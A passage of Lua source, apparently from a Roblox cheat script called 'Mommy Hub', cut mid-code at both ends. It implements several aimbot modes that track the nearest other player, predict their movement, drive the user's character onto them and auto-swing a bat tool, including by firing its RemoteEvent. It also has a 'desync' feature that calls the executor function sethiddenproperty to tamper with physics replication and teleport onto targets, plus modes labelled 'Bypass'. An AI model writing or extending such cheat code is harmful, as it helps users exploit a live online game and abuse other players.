		if not char then return nil end
		for _,tool in ipairs(char:GetChildren()) do
			if tool:IsA("Tool") then
				local n=tool.Name:lower()
				if n:find("bat") or n:find("slap") then return tool end
			end
		end
		local bp=LP:FindFirstChild("Backpack")
		if bp then
			for _,tool in ipairs(bp:GetChildren()) do
				if tool:IsA("Tool") then
					local n=tool.Name:lower()
					if n:find("bat") or n:find("slap") then return tool end
				end
			end
		end
		return nil
	end

	local function getAverageVelocity()
		if #CircleState.velocityHistory==0 then return Vector3.new(0,0,0) end
		local sum=Vector3.new(0,0,0)
		for _,vel in ipairs(CircleState.velocityHistory) do sum=sum+vel end
		return sum/#CircleState.velocityHistory
	end

	local function getAverageAcceleration()
		if #CircleState.accelerationHistory==0 then return Vector3.new(0,0,0) end
		local sum=Vector3.new(0,0,0)
		for _,a in ipairs(CircleState.accelerationHistory) do sum=sum+a end
		return sum/#CircleState.accelerationHistory
	end

	local function getAverageAerialVelocity()
		if #CircleState.aerialVelocityHistory==0 then return Vector3.new(0,0,0) end
		local sum=Vector3.new(0,0,0)
		for _,vel in ipairs(CircleState.aerialVelocityHistory) do
			sum=sum+Vector3.new(vel.X,0,vel.Z)
		end
		return sum/#CircleState.aerialVelocityHistory
	end

	local function getAverageVerticalVelocity()
		if #CircleState.verticalVelocityHistory==0 then return 0 end
		local sum=0
		for _,y in ipairs(CircleState.verticalVelocityHistory) do sum=sum+y end
		return sum/#CircleState.verticalVelocityHistory
	end

	local function detectMultiJump(currentYVel,wasRising)
		local t=tick()
		if CircleState.lastYVelocity<-5 and currentYVel>CircleCFG.UPWARD_VELOCITY_RESET_THRESHOLD then
			if t-CircleState.lastJumpTime<CircleCFG.MULTI_JUMP_DETECTION_WINDOW then return true end
			CircleState.lastJumpTime=t; return true
		end
		return false
	end

	local function isFallingFromHeight(currentPos,yVel)
		return (currentPos.Y-CircleState.groundHeight>CircleCFG.HIGH_JUMP_THRESHOLD) and yVel<CircleCFG.FALLING_SPEED_THRESHOLD
	end

	local function isAerialStrafing()
		if #CircleState.aerialVelocityHistory<3 then return false end
		local dc=0
		for i=2,#CircleState.aerialVelocityHistory do
			local v1=Vector3.new(CircleState.aerialVelocityHistory[i-1].X,0,CircleState.aerialVelocityHistory[i-1].Z)
			local v2=Vector3.new(CircleState.aerialVelocityHistory[i].X,0,CircleState.aerialVelocityHistory[i].Z)
			if v1.Magnitude>3 and v2.Magnitude>3 then
				if v1.Unit:Dot(v2.Unit)<CircleCFG.STRAFE_DETECTION_THRESHOLD then dc=dc+1 end
			end
		end
		return dc>=2
	end

	local function detectDirectionChange(currentVel)
		local horizontal=Vector3.new(currentVel.X,0,currentVel.Z)
		if horizontal.Magnitude<5 then return false end
		if CircleState.previousDirection then
			local dot=CircleState.previousDirection:Dot(horizontal.Unit)
			if dot<0.5 then
				local t=tick()
				if t-CircleState.lastDirectionChangeTime<CircleCFG.DIRECTION_CHANGE_DETECTION_TIME then
					CircleState.previousDirection=horizontal.Unit
					CircleState.lastDirectionChangeTime=t
					return true
				end
				CircleState.lastDirectionChangeTime=t
			end
		end
		CircleState.previousDirection=horizontal.Unit
		return false
	end

	local function isErraticMovement()
		if #CircleState.velocityHistory<3 then return false end
		local changes=0
		for i=2,#CircleState.velocityHistory do
			local v1=Vector3.new(CircleState.velocityHistory[i-1].X,0,CircleState.velocityHistory[i-1].Z)
			local v2=Vector3.new(CircleState.velocityHistory[i].X,0,CircleState.velocityHistory[i].Z)
			if v1.Magnitude>5 and v2.Magnitude>5 then
				if v1.Unit:Dot(v2.Unit)<0.3 then changes=changes+1 end
			end
		end
		return changes>=CircleCFG.ERRATIC_MOVEMENT_THRESHOLD
	end

	local function isInfiniteJumping()
		if #CircleState.velocityHistory<3 then return false end
		local yc=0
		for i=2,#CircleState.velocityHistory do
			if math.abs(CircleState.velocityHistory[i].Y-CircleState.velocityHistory[i-1].Y)>15 then yc=yc+1 end
		end
		return yc>=2
	end

	local function isJumpBoostCheat()
		return math.abs(CircleState.targetVelocity.Y)>CircleCFG.JUMPBOOST_Y_THRESHOLD and CircleState.highYVelocityTime>CircleCFG.JUMPBOOST_SUSTAINED_TIME
	end

	local function isExtremeJumpBoost()
		return math.abs(CircleState.targetVelocity.Y)>CircleCFG.EXTREME_JUMPBOOST_THRESHOLD
	end

	local function isFloating()
		return CircleState.airborneTime>CircleCFG.AIRBORNE_THRESHOLD and math.abs(CircleState.targetVelocity.Y)>CircleCFG.FLOAT_Y_THRESHOLD
	end

	local function checkAirborne(targetRoot)
		local params=RaycastParams.new()
		params.FilterType=Enum.RaycastFilterType.Exclude
		params.FilterDescendantsInstances={CircleState.targetPlayer.Character,LP.Character}
		local rayResult=workspace:Raycast(targetRoot.Position,Vector3.new(0,-100,0),params)
		if rayResult then CircleState.groundHeight=rayResult.Position.Y; return false end
		return true
	end

	local function clampVelocityChange(newVel,oldVel,maxChange)
		local delta=newVel-oldVel
		if delta.Magnitude>maxChange then return oldVel+(delta.Unit*maxChange) end
		return newVel
	end

	local function smoothVelocity(current,target,alpha)
		return current:Lerp(target,alpha)
	end

	local function predictAerialPosition(currentPos,velocity,dt,isStrafing,isFastFalling,isMultiJump)
		local horizVel=Vector3.new(velocity.X,0,velocity.Z)
		local vertVel=velocity.Y
		if isStrafing then
			local avgAerial=getAverageAerialVelocity()
			horizVel=Vector3.new(avgAerial.X,0,avgAerial.Z)*CircleCFG.AIR_CONTROL_FACTOR
		else
			horizVel=horizVel*CircleCFG.AIR_CONTROL_FACTOR
		end
		horizVel=horizVel*CircleCFG.AERIAL_VELOCITY_DECAY
		local gravityEffect=CircleCFG.GRAVITY*CircleCFG.GRAVITY_PREDICTION_WEIGHT
		if isMultiJump then gravityEffect=gravityEffect*0.3; vertVel=vertVel*0.9 end
		local verticalDisplacement
		if isFastFalling then
			verticalDisplacement=(vertVel*dt)-(0.5*gravityEffect*1.2*dt*dt)-(CircleCFG.FALLING_VERTICAL_LEAD*dt)
		else
			verticalDisplacement=(vertVel*dt)-(0.5*gravityEffect*dt*dt)
		end
		if vertVel>CircleCFG.RISING_THRESHOLD and not isMultiJump then
			verticalDisplacement=verticalDisplacement+(CircleCFG.VERTICAL_POSITION_LEAD*dt)
		end
		return currentPos+horizVel*dt+Vector3.new(0,verticalDisplacement,0)
	end

	local function predictServerPosition(currentPos,velocity,acceleration,ping,isQuickTurn,isAerial,isStrafing,isFastFalling,isMultiJump)
		local serverDelay=ping+CircleCFG.SERVER_TICKRATE
		if isQuickTurn then serverDelay=serverDelay*CircleCFG.QUICK_DIRECTION_CHANGE_MULTIPLIER end
		if isAerial then
			return predictAerialPosition(currentPos,velocity,serverDelay,isStrafing,isFastFalling,isMultiJump)
		end
		local predictedPos=currentPos+velocity*serverDelay
		if acceleration.Magnitude>1 then
			predictedPos=predictedPos+(acceleration*CircleCFG.ACCELERATION_PREDICTION_WEIGHT)*(serverDelay*serverDelay*0.5)
		end
		return predictedPos
	end

	local function createPredictionSphere()
		if CircleState.predictionSphere then CircleState.predictionSphere:Destroy() end
		CircleState.predictionSphere=Instance.new("Part")
		CircleState.predictionSphere.Name="PredictionSphere"
		CircleState.predictionSphere.Shape=Enum.PartType.Ball
		CircleState.predictionSphere.Size=Vector3.new(2,2,2)
		CircleState.predictionSphere.Anchored=true
		CircleState.predictionSphere.CanCollide=false
		CircleState.predictionSphere.Material=Enum.Material.Neon
		CircleState.predictionSphere.Color=Color3.fromRGB(255,105,240)
		CircleState.predictionSphere.Transparency=0.4
		local light=Instance.new("PointLight")
		light.Color=Color3.fromRGB(255,105,240)
		light.Range=8
		light.Brightness=2
		light.Parent=CircleState.predictionSphere
		local outline=Instance.new("Highlight")
		outline.FillTransparency=1
		outline.OutlineColor=Color3.fromRGB(255,150,255)
		outline.OutlineTransparency=0
		outline.Parent=CircleState.predictionSphere
		CircleState.predictionSphere.Parent=workspace
		return CircleState.predictionSphere
	end

	local function updatePredictionSphere(targetPosition,dt)
		if not CircleState.predictionSphere then return end
		local alpha=math.min(1,dt*CircleCFG.SPHERE_SMOOTH_SPEED)
		CircleState.predictionSphere.CFrame=CircleState.predictionSphere.CFrame:Lerp(CFrame.new(targetPosition),alpha)
	end

	local function updateRotationAngular(lookDirection,rootPart)
		if not rootPart then return end
		if lookDirection.Magnitude<0.01 then return end
		local currentLook=rootPart.CFrame.LookVector
		local targetDir=lookDirection.Unit
		local axis=currentLook:Cross(targetDir)
		local angle=math.asin(math.clamp(axis.Magnitude,-1,1))
		if axis.Magnitude>0.01 then
			local rotSpeed=80
			rootPart.AssemblyAngularVelocity=axis.Unit*angle*rotSpeed
		else
			rootPart.AssemblyAngularVelocity=Vector3.zero
		end
	end

	local function applyAutoBatDesync(targetRoot,rootPart)
		if not State.desyncBatToggled or not targetRoot or not rootPart then return end
		pcall(function()
			if sethiddenproperty then
				sethiddenproperty(rootPart,"PhysicsRepRootPart",targetRoot)
			end
		end)
		local targetPos=targetRoot.Position+Vector3.new(0,0.9,0)
		if (rootPart.Position-targetPos).Magnitude>8 then
			rootPart.CFrame=CFrame.new(targetPos)
		end
		local cam=workspace.CurrentCamera
		if cam then
			cam.CFrame=CFrame.new(cam.CFrame.Position,targetRoot.Position)
		end
	end

	local function startFollowing(char)
		local humanoid=char:FindFirstChildOfClass("Humanoid")
		local rootPart=char:FindFirstChild("HumanoidRootPart")
		if not humanoid or not rootPart then return end
		humanoid.AutoRotate=false
		if not CircleState.predictionSphere then createPredictionSphere() end
		if Conns.circle then Conns.circle:Disconnect() end
		Conns.circle=RunService.RenderStepped:Connect(function(dt)
			if not State.autoBatToggled then
				if Conns.circle then Conns.circle:Disconnect(); Conns.circle=nil end
				return
			end
			CircleState.targetPlayer=getNearestPlayer()
			if not CircleState.targetPlayer or not CircleState.targetPlayer.Character then
				if CircleState.predictionSphere then CircleState.predictionSphere.Transparency=1 end
				CircleState.targetPlayer=nil
				CircleState.lastTargetPos=nil
				CircleState.targetVelocity=Vector3.zero
				CircleState.smoothedVelocity=Vector3.zero
				CircleState.velocityHistory={}
				CircleState.accelerationHistory={}
				CircleState.aerialVelocityHistory={}
				CircleState.verticalVelocityHistory={}
				CircleState.aerialSmoothVelocity=Vector3.zero
				CircleState.airborneTime=0
				CircleState.highYVelocityTime=0
				CircleState.previousDirection=nil
				CircleState.wasAirborne=false
				CircleState.lastYVelocity=0
				CircleState.peakHeight=0
				CircleState.isMultiJumping=false
				return
			end
			local targetRoot=CircleState.targetPlayer.Character:FindFirstChild("HumanoidRootPart")
			if not targetRoot then
				if CircleState.predictionSphere then CircleState.predictionSphere.Transparency=1 end
				return
			end
			applyAutoBatDesync(targetRoot,rootPart)
			if CircleState.predictionSphere then CircleState.predictionSphere.Transparency=0.4 end
			local tool=getCircleCombatTool(char)
			if tool and tool.Parent~=char then pcall(function() humanoid:EquipTool(tool) end) end
			local targetPos=targetRoot.Position
			local myPos=rootPart.Position
			if CircleState.lastTargetPos then
				local deltaPos=targetPos-CircleState.lastTargetPos
				local rawVelocity=deltaPos/dt
				rawVelocity=clampVelocityChange(rawVelocity,CircleState.targetVelocity,CircleCFG.MAX_VELOCITY_CHANGE)
				local horizontalVel=Vector3.new(rawVelocity.X,0,rawVelocity.Z)
				if horizontalVel.Magnitude>CircleCFG.MAX_HORIZONTAL_VELOCITY then
					horizontalVel=horizontalVel.Unit*CircleCFG.MAX_HORIZONTAL_VELOCITY
					rawVelocity=Vector3.new(horizontalVel.X,rawVelocity.Y,horizontalVel.Z)
				end
				local currentAcceleration=(rawVelocity-CircleState.targetVelocity)/dt
				table.insert(CircleState.accelerationHistory,currentAcceleration)
				if #CircleState.accelerationHistory>CircleState.MAX_ACCEL_HISTORY then table.remove(CircleState.accelerationHistory,1) end
				table.insert(CircleState.verticalVelocityHistory,rawVelocity.Y)
				if #CircleState.verticalVelocityHistory>CircleState.MAX_VERTICAL_HISTORY then table.remove(CircleState.verticalVelocityHistory,1) end
				CircleState.targetVelocity=rawVelocity
				CircleState.smoothedVelocity=smoothVelocity(CircleState.smoothedVelocity,CircleState.targetVelocity,CircleCFG.VELOCITY_SMOOTHING)
				table.insert(CircleState.velocityHistory,CircleState.targetVelocity)
				if #CircleState.velocityHistory>CircleState.MAX_HISTORY then table.remove(CircleState.velocityHistory,1) end
			end
			CircleState.lastTargetPos=targetPos
			if math.abs(CircleState.targetVelocity.Y)>CircleCFG.JUMPBOOST_Y_THRESHOLD then
				CircleState.highYVelocityTime=CircleState.highYVelocityTime+dt
			else
				CircleState.highYVelocityTime=0
			end
			local isAirborne=checkAirborne(targetRoot)
			if isAirborne then
				CircleState.airborneTime=CircleState.airborneTime+dt
				if targetPos.Y>CircleState.peakHeight then CircleState.peakHeight=targetPos.Y end
				if CircleState.airborneTime>=CircleCFG.MIN_AIRBORNE_TIME then
					table.insert(CircleState.aerialVelocityHistory,CircleState.targetVelocity)
					if #CircleState.aerialVelocityHistory>CircleState.MAX_AERIAL_HISTORY then table.remove(CircleState.aerialVelocityHistory,1) end
					CircleState.aerialSmoothVelocity=smoothVelocity(CircleState.aerialSmoothVelocity,CircleState.targetVelocity,CircleCFG.AERIAL_SMOOTHING)
				end
				CircleState.wasAirborne=true
			else
				CircleState.airborneTime=0
				CircleState.wasAirborne=false
				CircleState.aerialVelocityHistory={}
				CircleState.aerialSmoothVelocity=Vector3.zero
				CircleState.lastGroundedPosition=targetPos
				CircleState.peakHeight=0
			end
			local isJumping=math.abs(CircleState.targetVelocity.Y)>CircleCFG.JUMP_THRESHOLD
			local isInfJump=isInfiniteJumping()
			local isFloater=isFloating()
			local isJumpBoost=isJumpBoostCheat()
			local isExtremeBoost=isExtremeJumpBoost()
			local isErratic=isErraticMovement()
			local avgVelocity=getAverageVelocity()
			local avgAcceleration=getAverageAcceleration()
			local isQuickTurn=detectDirectionChange(CircleState.targetVelocity)
			local isStrafing=isAerialStrafing()
			local isTrulyAirborne=isAirborne and CircleState.airborneTime>=CircleCFG.MIN_AIRBORNE_TIME
			local wasRising=CircleState.lastYVelocity>CircleCFG.RISING_THRESHOLD
			CircleState.isMultiJumping=detectMultiJump(CircleState.targetVelocity.Y,wasRising)
			local isFastFalling=isFallingFromHeight(targetPos,CircleState.targetVelocity.Y)
			local avgYVel=getAverageVerticalVelocity()
			CircleState.lastYVelocity=CircleState.targetVelocity.Y
			local predictionVel=CircleState.targetVelocity
			local predictionAccel=avgAcceleration
			local useCurrentPos=false
			if isExtremeBoost then
				useCurrentPos=true
				predictionVel=Vector3.new(avgVelocity.X,0,avgVelocity.Z)
				predictionAccel=Vector3.zero
			elseif isJumpBoost then
				local avgH=Vector3.new(avgVelocity.X,0,avgVelocity.Z)
				predictionVel=Vector3.new(avgH.X,CircleState.targetVelocity.Y*0.15,avgH.Z)
				predictionAccel=Vector3.new(avgAcceleration.X,0,avgAcceleration.Z)
			elseif isInfJump or isFloater then
				local avgH=Vector3.new(avgVelocity.X,0,avgVelocity.Z)
				predictionVel=Vector3.new(avgH.X,CircleState.targetVelocity.Y*0.5,avgH.Z)
				predictionAccel=Vector3.new(avgAcceleration.X*0.5,0,avgAcceleration.Z*0.5)
			elseif isTrulyAirborne and isStrafing then
				local avgAerial=getAverageAerialVelocity()
				predictionVel=Vector3.new(
					CircleState.aerialSmoothVelocity.X*CircleCFG.AERIAL_DIRECTION_CHANGE_WEIGHT+avgAerial.X*(1-CircleCFG.AERIAL_DIRECTION_CHANGE_WEIGHT),
					avgYVel,
					CircleState.aerialSmoothVelocity.Z*CircleCFG.AERIAL_DIRECTION_CHANGE_WEIGHT+avgAerial.Z*(1-CircleCFG.AERIAL_DIRECTION_CHANGE_WEIGHT)
				)
				predictionAccel=Vector3.new(avgAcceleration.X*0.3,0,avgAcceleration.Z*0.3)
			elseif isTrulyAirborne then
				predictionVel=Vector3.new(CircleState.aerialSmoothVelocity.X,avgYVel,CircleState.aerialSmoothVelocity.Z)
				predictionAccel=Vector3.zero
			elseif isErratic then
				predictionVel=Vector3.new(CircleState.smoothedVelocity.X,CircleState.targetVelocity.Y,CircleState.smoothedVelocity.Z)
				predictionAccel=Vector3.new(avgAcceleration.X*0.7,0,avgAcceleration.Z*0.7)
			end
			local serverPredictedPos
			if useCurrentPos then
				serverPredictedPos=targetPos
			else
				serverPredictedPos=predictServerPosition(targetPos,predictionVel,predictionAccel,CircleState.currentPing,isQuickTurn,isTrulyAirborne,isStrafing,isFastFalling,CircleState.isMultiJumping)
			end
			local predTime=CircleCFG.PREDICTION_TIME*1.1
			if isErratic then predTime=predTime*0.6
			elseif isQuickTurn then predTime=predTime*1.2
			elseif isTrulyAirborne and isStrafing then predTime=predTime*0.7
			elseif isTrulyAirborne and isFastFalling then predTime=predTime*1.3
			elseif isTrulyAirborne then predTime=predTime*0.85 end
			local predictedPos
			if isTrulyAirborne then
				predictedPos=predictAerialPosition(serverPredictedPos,predictionVel,predTime,isStrafing,isFastFalling,CircleState.isMultiJumping)
			else
				predictedPos=serverPredictedPos+predictionVel*predTime
			end
			local verticalOffset=Vector3.new(0,0,0)
			if not isTrulyAirborne and not isExtremeBoost and not isJumpBoost and not isInfJump then
				if CircleState.targetVelocity.Y<CircleCFG.FALLING_THRESHOLD then
					verticalOffset=Vector3.new(0,CircleState.targetVelocity.Y*CircleCFG.VERTICAL_OFFSET_MULTIPLIER,0)
				elseif CircleState.targetVelocity.Y>CircleCFG.RISING_THRESHOLD then
					verticalOffset=Vector3.new(0,CircleState.targetVelocity.Y*CircleCFG.VERTICAL_OFFSET_MULTIPLIER,0)
				end
			end
			predictedPos=predictedPos+verticalOffset
			local interceptOffset=Vector3.new(0,0,0)
			local horizontalVel=Vector3.new(predictionVel.X,0,predictionVel.Z)
			if horizontalVel.Magnitude>1 and not useCurrentPos then
				interceptOffset=horizontalVel.Unit*CircleCFG.PREDICT_AHEAD
			end
			local interceptPoint=predictedPos+interceptOffset
			updatePredictionSphere(interceptPoint,dt)
			local toTarget=interceptPoint-myPos
			if toTarget.Magnitude>0.1 then updateRotationAngular(toTarget,rootPart) end
			local actualDistance=(targetPos-myPos).Magnitude
			if actualDistance<=CircleCFG.ACTIVATE_DISTANCE then
				local currentTime=tick()
				if currentTime-CircleState.lastActivationTime>=0.3 then
					if useCurrentPos or (isErratic and not isTrulyAirborne) then
						interceptPoint=serverPredictedPos
					elseif isTrulyAirborne then
						interceptPoint=predictAerialPosition(serverPredictedPos,predictionVel,CircleCFG.ACTIVATION_DELAY,isStrafing,isFastFalling,CircleState.isMultiJumping)
					else
						interceptPoint=serverPredictedPos+predictionVel*CircleCFG.ACTIVATION_DELAY
					end
					local tool=getCircleCombatTool(char)
					if tool then
						if tool.Parent~=char then pcall(function() humanoid:EquipTool(tool) end) end
						pcall(function() tool:Activate() end)
						local ev=tool:FindFirstChildWhichIsA("RemoteEvent")
						if ev then pcall(function() ev:FireServer() end) end
					end
					CircleState.lastActivationTime=currentTime
				end
			end
			local direction=interceptPoint-myPos
			if direction.Magnitude>CircleCFG.MIN_FOLLOW_DISTANCE then
				local dirUnit=direction.Unit
				CircleCFG.FOLLOW_SPEED = State.autoBatSpeed or CircleCFG.FOLLOW_SPEED
				CircleCFG.MAX_SPEED = State.autoBatSpeed or CircleCFG.MAX_SPEED
				local currentSpeed=CircleCFG.FOLLOW_SPEED
				if isJumping then currentSpeed=currentSpeed*CircleCFG.JUMP_SPEED_BOOST end
				if isExtremeBoost then currentSpeed=currentSpeed*1.3
				elseif isJumpBoost or isInfJump or isFloater then currentSpeed=currentSpeed*1.15 end
				if isErratic then currentSpeed=currentSpeed*0.9
				elseif isQuickTurn then currentSpeed=currentSpeed*1.1
				elseif isTrulyAirborne and isStrafing then currentSpeed=currentSpeed*0.95
				elseif isTrulyAirborne and isFastFalling then currentSpeed=currentSpeed*1.15
				elseif isTrulyAirborne then currentSpeed=currentSpeed*1.05 end
				currentSpeed=math.min(currentSpeed,CircleCFG.MAX_SPEED)
				rootPart.AssemblyLinearVelocity=dirUnit*currentSpeed
			else
				rootPart.AssemblyLinearVelocity=Vector3.new(0,rootPart.AssemblyLinearVelocity.Y*0.5,0)
			end
		end)
	end

	local function stopCircle()
		if Conns.circle then Conns.circle:Disconnect(); Conns.circle=nil end
		if CircleState.predictionSphere then CircleState.predictionSphere:Destroy(); CircleState.predictionSphere=nil end
		local char=LP.Character
		if char then
			local hum=char:FindFirstChildOfClass("Humanoid")
			if hum then hum.AutoRotate=true end
			local root=char:FindFirstChild("HumanoidRootPart")
			if root then root.AssemblyAngularVelocity=Vector3.zero end
		end
		CircleState.targetPlayer=nil
		CircleState.lastTargetPos=nil
		CircleState.targetVelocity=Vector3.zero
		CircleState.smoothedVelocity=Vector3.zero
		CircleState.velocityHistory={}
		CircleState.accelerationHistory={}
		CircleState.aerialVelocityHistory={}
		CircleState.verticalVelocityHistory={}
		CircleState.aerialSmoothVelocity=Vector3.zero
		CircleState.airborneTime=0
		CircleState.highYVelocityTime=0
		CircleState.previousDirection=nil
		CircleState.wasAirborne=false
		CircleState.lastYVelocity=0
		CircleState.peakHeight=0
		CircleState.groundHeight=0
		CircleState.isMultiJumping=false
		CircleState.lastActivationTime=0
	end

	local function setCircleState(enabled)
		State.autoBatToggled=enabled
		if enabled then
			local char=LP.Character
			if char then startFollowing(char) end
		else
			stopCircle()
		end
		if saveConfig then saveConfig() end
		if setAutoBat then setAutoBat(enabled) end
	end

	startBatAimbot = function()
		if false then return end
		if State.autoPlayEnabled then
			State.autoPlayEnabled=false; if setAutoPlay then setAutoPlay(false) end; if mobBtnRefs.autoPlay then mobBtnRefs.autoPlay(false) end; stopAutoPlay()
		end
		if State.desyncBatToggled then
			State.desyncBatToggled=false; if setDesyncBat then setDesyncBat(false) end; if mobBtnRefs.batDesync then mobBtnRefs.batDesync(false) end; setDesyncBatEnabled(false)
		end
		if Conns.desyncBatV2 then stopDesyncBatV2() end
		if State.antiDesyncToggled then
			State.antiDesyncToggled=false; if setAntiDesync then setAntiDesync(false) end; if mobBtnRefs.antiDesync then mobBtnRefs.antiDesync(false) end; stopAntiDesync()
		end
		if State.autoTPEnabled then stopAutoTP() end
		setCircleState(true)
	end

	stopBatAimbot = function()
		setCircleState(false)
		local char=LP.Character
		local root=char and char:FindFirstChild("HumanoidRootPart")
		if root then
			root.AssemblyLinearVelocity=Vector3.zero
			root.AssemblyAngularVelocity=Vector3.zero
		end
		local hum=char and char:FindFirstChildOfClass("Humanoid")
		if hum then hum.AutoRotate=true end
		if State.autoTPEnabled then startAutoTP() end
	end

	-- Mommy Hub aimbots (Normal + Bypass); old Circle engine kept as a 3rd mode
	do
	local circleStart, circleStop = startBatAimbot, stopBatAimbot
-- ================================================================
--   AIMBOT — SOURCE BYPASS
-- ================================================================
local sourceBypassConnection=nil
local sourceBypassPreviousAutoRotate=nil
local sourceBypassPrediction={}
local sourceBypassNextSwingAt=0
local function sourceBypassTarget(root)
    local closest,distance=nil,math.huge
    for _,player in ipairs(Players:GetPlayers()) do
        local character=player~=LP and player.Character; local targetRoot=character and character:FindFirstChild("HumanoidRootPart"); local humanoid=character and character:FindFirstChildOfClass("Humanoid")
        if targetRoot and humanoid and humanoid.Health>0 then local d=(targetRoot.Position-root.Position).Magnitude; if d<distance then closest,distance=targetRoot,d end end
    end
    return closest
end
local function stopSourceBypassAimbot()
    if sourceBypassConnection then sourceBypassConnection:Disconnect(); sourceBypassConnection=nil end
    local char=LP.Character; local root=char and char:FindFirstChild("HumanoidRootPart"); local hum=char and char:FindFirstChildOfClass("Humanoid")
    if root then root.AssemblyLinearVelocity=Vector3.zero; root.AssemblyAngularVelocity=Vector3.zero end
    if hum then hum.AutoRotate=sourceBypassPreviousAutoRotate==nil and true or sourceBypassPreviousAutoRotate; hum.PlatformStand=false end
    sourceBypassPreviousAutoRotate=nil; sourceBypassPrediction={}; sourceBypassNextSwingAt=0
end
local function startSourceBypassAimbot()
    if sourceBypassConnection then return end
    local initial=LP.Character and LP.Character:FindFirstChildOfClass("Humanoid"); if initial then sourceBypassPreviousAutoRotate=initial.AutoRotate; initial.AutoRotate=false end
    sourceBypassConnection=RunService.RenderStepped:Connect(function()
        if not State.autoBatToggled then return end
        local char=LP.Character; local root=char and char:FindFirstChild("HumanoidRootPart"); local hum=char and char:FindFirstChildOfClass("Humanoid")
        if not root or not hum or hum.Health<=0 then return end
        hum.AutoRotate=false
        local bat=findBat(); if bat and bat.Parent~=char then pcall(function() hum:EquipTool(bat) end) end
        local target=sourceBypassTarget(root); if not target then return end
        local now=tick(); local data=sourceBypassPrediction[target] or {position=target.Position,time=now,velocity=Vector3.zero}; sourceBypassPrediction[target]=data
        local elapsed=math.clamp(now-data.time,1/120,0.25); local velocity=(target.Position-data.position)/elapsed; if velocity.Magnitude>80 then velocity=velocity.Unit*80 end
        data.velocity=data.velocity:Lerp(velocity,0.25); data.position,data.time=target.Position,now
        local aim=target.Position+data.velocity*math.clamp(data.velocity.Magnitude/130,0.05,0.12)+Vector3.new(0,1,0); local toAim=aim-root.Position; local flat=Vector3.new(toAim.X,0,toAim.Z)
        if toAim.Magnitude>0.01 and flat.Magnitude>0.01 then
            local yawError=(math.deg(math.atan2(-flat.X,-flat.Z))-root.Orientation.Y+180)%360-180; local pitchError=(math.deg(math.atan2(toAim.Y,flat.Magnitude))-root.Orientation.X+180)%360-180
            local yawRate=math.clamp(math.rad(yawError)*285,-28,28); local pitchRate=math.clamp(math.rad(pitchError)*285,-28,28); local yaw=math.rad(root.Orientation.Y)
            root.AssemblyAngularVelocity=Vector3.new(0,yawRate,0)+Vector3.new(math.cos(yaw),0,-math.sin(yaw))*pitchRate
        else root.AssemblyAngularVelocity=Vector3.zero end
        local unit=toAim.Magnitude>0.01 and toAim.Unit or Vector3.zero; local offset=aim-unit*-2.8+Vector3.new(0,4.75,0)-root.Position; local horizontal=Vector3.new(offset.X,0,offset.Z)
        local speed=math.max(tonumber(State.autoBatSpeed) or 58,1); local movement=horizontal.Magnitude>0.1 and horizontal.Unit*speed or Vector3.zero; local vertical=math.abs(offset.Y)>0.1 and Vector3.new(0,math.sign(offset.Y)*52,0) or Vector3.new(0,-2,0)
        root.AssemblyLinearVelocity=movement+vertical; if horizontal.Magnitude>0.5 then pcall(function() hum:Move(horizontal.Unit,false) end) end
        if (root.Position-target.Position).Magnitude<=8 and bat and bat.Parent==char and os.clock()>=sourceBypassNextSwingAt then sourceBypassNextSwingAt=os.clock()+0.08; pcall(function() bat:Activate() end) end
    end)
end

-- Separate Bypass mode: the source script's default predicted chase engine.
local predictedConnection=nil
local predictedPreviousAutoRotate=nil
local predictedData={lastPosition=nil,velocity=Vector3.zero,lastSmoothed=nil,accelerations={},lastSwingAt=0}
local function stopPredictedAimbot()
	if predictedConnection then predictedConnection:Disconnect(); predictedConnection=nil end
	local char=LP.Character; local root=char and char:FindFirstChild("HumanoidRootPart"); local hum=char and char:FindFirstChildOfClass("Humanoid")
	if root then root.AssemblyLinearVelocity=Vector3.zero; root.AssemblyAngularVelocity=Vector3.zero end
	if hum then hum.AutoRotate=predictedPreviousAutoRotate==nil and true or predictedPreviousAutoRotate; hum.PlatformStand=false end
	predictedPreviousAutoRotate=nil; predictedData={lastPosition=nil,velocity=Vector3.zero,lastSmoothed=nil,accelerations={},lastSwingAt=0}
end
local function startPredictedAimbot()
	if predictedConnection then return end
	local initial=LP.Character and LP.Character:FindFirstChildOfClass("Humanoid"); if initial then predictedPreviousAutoRotate=initial.AutoRotate; initial.AutoRotate=false end
	predictedConnection=RunService.RenderStepped:Connect(function(deltaTime)
		if not State.autoBatToggled then return end
		local char=LP.Character; local root=char and char:FindFirstChild("HumanoidRootPart"); local hum=char and char:FindFirstChildOfClass("Humanoid")
		if not root or not hum or hum.Health<=0 then return end
		hum.AutoRotate=false
		local bat=findBat(); if bat and bat.Parent~=char then pcall(function() hum:EquipTool(bat) end) end
		local target=sourceBypassTarget(root); if not target then predictedData.lastPosition=nil; return end
		local data=predictedData; local targetPosition=target.Position; local dt=math.max(deltaTime or 1/60,1/240); local rawVelocity=Vector3.zero
		if data.lastPosition then rawVelocity=(targetPosition-data.lastPosition)/dt; local delta=rawVelocity-data.velocity; if delta.Magnitude>150 then rawVelocity=data.velocity+delta.Unit*150 end end
		data.lastPosition=targetPosition; data.velocity=data.velocity:Lerp(rawVelocity,0.2)
		if data.lastSmoothed then table.insert(data.accelerations,(data.velocity-data.lastSmoothed)/dt); if #data.accelerations>4 then table.remove(data.accelerations,1) end end; data.lastSmoothed=data.velocity
		local acceleration=Vector3.zero; for _,value in ipairs(data.accelerations) do acceleration+=value end; if #data.accelerations>0 then acceleration/=#data.accelerations end
		local delay=0.08+1/60; local predicted=targetPosition+data.velocity*delay+acceleration*0.3*(delay*delay*0.5); local targetHumanoid=target.Parent and target.Parent:FindFirstChildOfClass("Humanoid"); local time=0.22*1.1
		predicted+=data.velocity*time; if targetHumanoid and targetHumanoid.FloorMaterial==Enum.Material.Air then predicted+=Vector3.new(0,-0.5*196.2*time*time,0) end; local flat=Vector3.new(data.velocity.X,0,data.velocity.Z); if flat.Magnitude>1 then predicted+=flat.Unit*2 end
		local toTarget=predicted-root.Position; if toTarget.Magnitude>0.01 then local axis=root.CFrame.LookVector:Cross(toTarget.Unit); local angle=math.asin(math.clamp(axis.Magnitude,-1,1)); root.AssemblyAngularVelocity=axis.Magnitude>0.01 and axis.Unit*angle*80 or Vector3.zero end
		if (targetPosition-root.Position).Magnitude<=13 and bat and bat.Parent==char and tick()-data.lastSwingAt>=0.3 then data.lastSwingAt=tick(); pcall(function() bat:Activate() end) end
